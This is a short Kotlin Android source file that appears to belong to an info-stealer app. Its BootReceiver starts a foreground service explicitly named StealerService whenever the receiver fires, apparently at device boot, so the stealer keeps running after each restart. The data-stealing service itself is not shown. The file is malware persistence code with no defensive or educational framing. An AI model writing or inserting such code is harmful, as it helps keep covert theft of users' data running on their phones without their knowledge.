package com.eltungtungsahur.com

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import androidx.core.content.ContextCompat

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        ContextCompat.startForegroundService(ctx, Intent(ctx, StealerService::class.java))
    }
}
